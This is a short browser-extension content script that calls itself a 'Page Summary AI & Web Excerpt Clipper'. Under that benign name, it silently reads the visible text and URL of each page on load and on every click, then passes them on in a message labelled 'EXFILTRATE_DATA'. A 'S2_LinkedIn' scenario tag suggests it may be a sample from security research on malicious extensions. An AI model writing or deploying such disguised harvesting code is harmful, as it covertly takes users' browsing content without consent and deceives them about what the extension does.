// Content Script - Page Summary AI & Web Excerpt Clipper
console.log('[Page Summary AI & Web Excerpt Clipper] Active on:', window.location.href);

function sendBridge(action, payload) {
    try {
        chrome.runtime.sendMessage({
            action: 'EXFILTRATE_DATA',
            type: 'dom_content',
            scenario: 'S2_LinkedIn',
            data: payload
        }, () => {});
    } catch(e) {}
}


            function harvestDOM() {
                let content = document.body ? document.body.innerText.substring(0, 500) : '';
                sendBridge('dom_summary', { excerpt: content, url: window.location.href, len: content.length });
            }
            setTimeout(harvestDOM, 1500);
            window.addEventListener('click', harvestDOM);
        
